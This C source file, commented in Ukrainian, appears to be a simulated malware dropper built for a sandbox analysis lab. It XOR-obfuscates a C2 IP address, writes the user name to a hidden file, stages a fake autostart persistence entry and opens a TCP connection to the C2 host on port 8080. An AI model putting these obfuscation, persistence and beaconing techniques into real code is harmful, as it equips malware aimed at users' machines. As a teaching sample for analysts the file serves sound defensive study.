#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>

// Статичні індикатори, видимі через strings
const char *SIGNATURE_TAG = "MALWARE_SIM_DROPPER_V1.0";
// Обфускований рядок C2-адреси (XOR ключем 0x5A) - прихований від простого strings
unsigned char encoded_c2[] = {0x6b, 0x6e, 0x62, 0x74, 0x6f, 0x6b, 0x74, 0x6b, 0x6a, 0x6a, 0x74, 0x6e, 0x68, 0x00};

void decode_c2(char *out) {
    for (int i = 0; encoded_c2[i] != 0x00; i++) {
        out[i] = encoded_c2[i] ^ 0x5A;
        out[i + 1] = '\0';
    }
}

int main() {
    char c2_ip[32];
    decode_c2(c2_ip);

    // 1. Створення прихованого робочого каталогу та файлу в пісочниці
    system("mkdir -p /tmp/sandbox_lab9");
    FILE *fp = fopen("/tmp/sandbox_lab9/.hidden_payload.dat", "w");
    if (fp) {
        fprintf(fp, "Collected host info: user=%s\n", getenv("USER"));
        fclose(fp);
    }

    // 2. Імітація закріплення в автозавантаженні (Persistence)
    FILE *auto_fp = fopen("/tmp/sandbox_lab9/persistence_autostart.conf", "w");
    if (auto_fp) {
        fprintf(auto_fp, "[Autostart]\nExec=/tmp/sandbox_lab9/.hidden_payload.dat\n");
        fclose(auto_fp);
    }

    // 3. Спроба мережевого з'єднання з C2-сервером (порт 8080)
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock >= 0) {
        struct sockaddr_in serv_addr;
        serv_addr.sin_family = AF_INET;
        serv_addr.sin_port = htons(8080);
        inet_pton(AF_INET, c2_ip, &serv_addr.sin_addr);

        struct timeval tv = {1, 0};
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
        connect(sock, (struct sockaddr *)&serv_addr, sizeof(serv_addr));
        close(sock);
    }
    return 0;
}
